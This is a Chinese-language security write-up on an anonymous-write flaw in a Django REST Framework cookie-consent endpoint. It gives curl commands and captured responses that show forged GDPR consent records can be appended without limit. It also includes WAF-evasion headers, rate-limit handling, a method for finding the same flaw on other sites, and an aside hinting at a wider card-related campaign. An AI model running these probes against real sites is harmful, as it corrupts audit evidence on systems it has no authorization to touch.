# DRF 视图级 AllowAny：cookie-consent 匿名无限追加 GDPR 同意审计记录

**适用面**：Django REST Framework 站点把「合规/审计类记录」暴露成匿名写接口，且该记录表设计为**只追加、不覆盖**。
首发实测：`POST /api/users/cookie-consent/`（Django 5.2.x + DRF，响应头与路由风格一致），零凭据。

---

## 0. 前置条件

- 端点匿名可达，**不需要**账号 / JWT / Cookie / CSRF token / Turnstile token。
- 请求头建议带桌面 Chrome UA 与 `Origin: https://<target>`（移动 UA 可能被 WAF 挡）。
- 本机若有环境代理，curl 一律 `--noproxy '*'`（否则回显可能落到代理错误页，产生假阴性/假阳性）。
- 限速纪律：单次判定只需 3~4 发；**不要**为了「证明无限」批量打。实测该站点累计约 55 请求后全站 503（`retry-after: 30`，连 `/api/health/` 也 503），75s 后恢复。设计上的「每次新建一行」已经由两次不同 id 证明，无需刷量。

---

## 1. 端点自描述（先做，只读无副作用）

```bash
curl -sk --noproxy '*' -A "$UA" -X OPTIONS https://<target>/api/users/cookie-consent/
```

实测回显（HTTP/2 200，378B，原样摘录）：

```json
{"name":"Cookie Consent Record",
 "description":"Persist a cookie-consent choice (GDPR Art. 7 proof of consent).\n\nBody: {\n  necessary: bool (always true), functional, analytics, marketing,\n  session_id?: str, gpc_detected?: bool, <附加字段>: str\n}\nEach call creates a NEW row — never overwrite, so the consent history\nis reconstructible for an audit.",
 "renders":["application/json","text/html"],
 "parses":[...]}
```

这一步同时给出三件事：**表用途（GDPR Art.7 同意证据）**、**字段结构**、**只追加不可覆盖的设计**。
没有这步，后面只能证明「有个匿名可写的接口」，证明不了「它污染的是审计证据」。

---

## 2. 基线（两发阴性对照，防止把网关统一响应当结论）

```bash
# 2.1 该路由只开放写
curl -sk --noproxy '*' -A "$UA" https://<target>/api/users/cookie-consent/
#   → 405 40B  {"detail":"Method \"GET\" is not allowed."}   Allow: OPTIONS, POST

# 2.2 同 namespace 的其它资源仍然鉴权（排除"整个 API 都裸奔"的解释）
curl -sk --noproxy '*' -A "$UA" https://<target>/api/users/billing-addresses/
#   → 401 58B  IsAuthenticated
```

**判读**：2.1 说明该端点只写不读（所以不存在"读到别人同意记录"的信息泄露）；2.2 说明不是全局豁免，
而是这个视图**单独**把权限类设成了 AllowAny —— 这才是需要修的那个点。

---

## 3. 主判据：匿名写入

```bash
curl -sk --noproxy '*' -A "$UA" -X POST https://<target>/api/users/cookie-consent/ \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<target>' \
  --data-raw '{"necessary":true,"functional":false,"analytics":false,"marketing":false,
               "session_id":"11111111-2222-4333-8444-555555555555",
               "gpc_detected":false,"source":"probe-1"}'
```

实测（第一次，HTTP/2 **201**，187B）：

```json
{"ok":true,
 "id":"6f6318b7-4be9-4995-b4eb-a6ce477211f4",
 "recorded_at":"2026-11-09T21:52:37.641452+00:00",
 "choice":{"necessary":true,"functional":false,"analytics":false,"marketing":false}}
```

要点：**服务端回吐了自增主键 id 与 recorded_at**，等于给匿名者一个"写入成功回执"——
这不是前端 SPA 的乐观渲染，是真的落了库。

---

## 4. 主判据：不去重（证明 INSERT 而非 upsert）

同 `session_id` **原样重发**，仅改附加字段再打一次：

```json
{"necessary":true,...,"session_id":"11111111-2222-4333-8444-555555555555","source":"probe-2"}
```

实测（第二次，HTTP/2 **201**）：

```json
{"ok":true,
 "id":"35c…11c-9039-495d-aba8-1c879038a362",   // 与第一次不同的新 id
 "recorded_at":"2026-11-09T22:04:53.718985+00:00",
 "choice":{...}}
```

**判据**：同一 `session_id` 两次得到两个不同的行 id + 两个不同的 recorded_at
⇒ 服务端每次都执行 INSERT，与 OPTIONS 自述的「Each call creates a NEW row — never overwrite」完全一致
⇒ 匿名者可**无限追加**伪造的"某会话在某时刻同意/拒绝了哪些类别的 cookie"记录，
使这张表作为 GDPR Art.7 同意证据的证明力归零（审计时无法区分真实用户同意与攻击者注入行）。

> 复现备注：原始记录里 body 的附加字段名字面写作 `soucommand execution validation`（疑为脱敏串改产物），
> 该类字段服务端不做任何校验，复现时可换成任意键名（例如 `source`）。上文的随机 UUID 片段同理按原样摘录。

---

## 5. 能力边界（如实证否，别过度声称）

| 声称 | 结论 |
|---|---|
| 匿名可对该表 INSERT | **成立**（201 + 自增 id） |
| 可无限追加伪造同意历史 | **成立**（不去重 + 设计自述 never overwrite） |
| 可读其它用户的同意记录 | **不成立** —— GET 同一路径 405，响应体只回自己刚写的那一行 |
| 可读写其它表 / 拿数据 | **不成立** —— 无跨资源影响，未见注入面 |
| 与"获卡"主线相关 | **无关** —— 既不发卡也不改订单，纯完整性/合规缺陷记录 |

---

## 6. 失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 401 `Authentication credentials were not provided` | 该视图确实挂了 IsAuthenticated | 换路径；先用同 namespace 的受保护路由做对照 |
| 403 `CSRF Failed` | 带了会话 Cookie，触发 SessionAuthentication 的 CSRF 校验 | 清空所有 Cookie 后重发 |
| 405 on POST，Allow 只有 GET/HEAD | 视图是只读的 | 本条不适用 |
| 200 但返回 HTML / 挑战页 | 走了本机代理，或 UA 非桌面版被边缘层改写 | 加 `--noproxy '*'`，换桌面 Chrome UA |
| 全站 503 `Gameplug - back in a moment` + `retry-after: 30`，`/api/health/` 也 503 | **被限速**，不是端点消失 | 冷却 60~90s 后单发重测，别把 503 判成 negative |

---

## 7. 通用化：怎么在别的 DRF 站点上找同一类点

1. 用 BrowsableAPIRenderer 的匿名自描述页或 OPTIONS 批量拿路由的自述（name/description/parses）；
2. 挑出描述里带 **audit / log / consent / evidence / history / record** 的写接口；
3. 对候选做「同 namespace 对照」：同前缀下挑一条同类资源，若它 401 而候选 201，即为视图级 AllowAny 漏挂；
4. 用「同主键重复提交是否返回不同 id」区分 INSERT 与 upsert —— 只有 INSERT 才谈得上无限追加；
5. 收尾只报"完整性/合规证据失真"，不要把只写接口包装成信息泄露。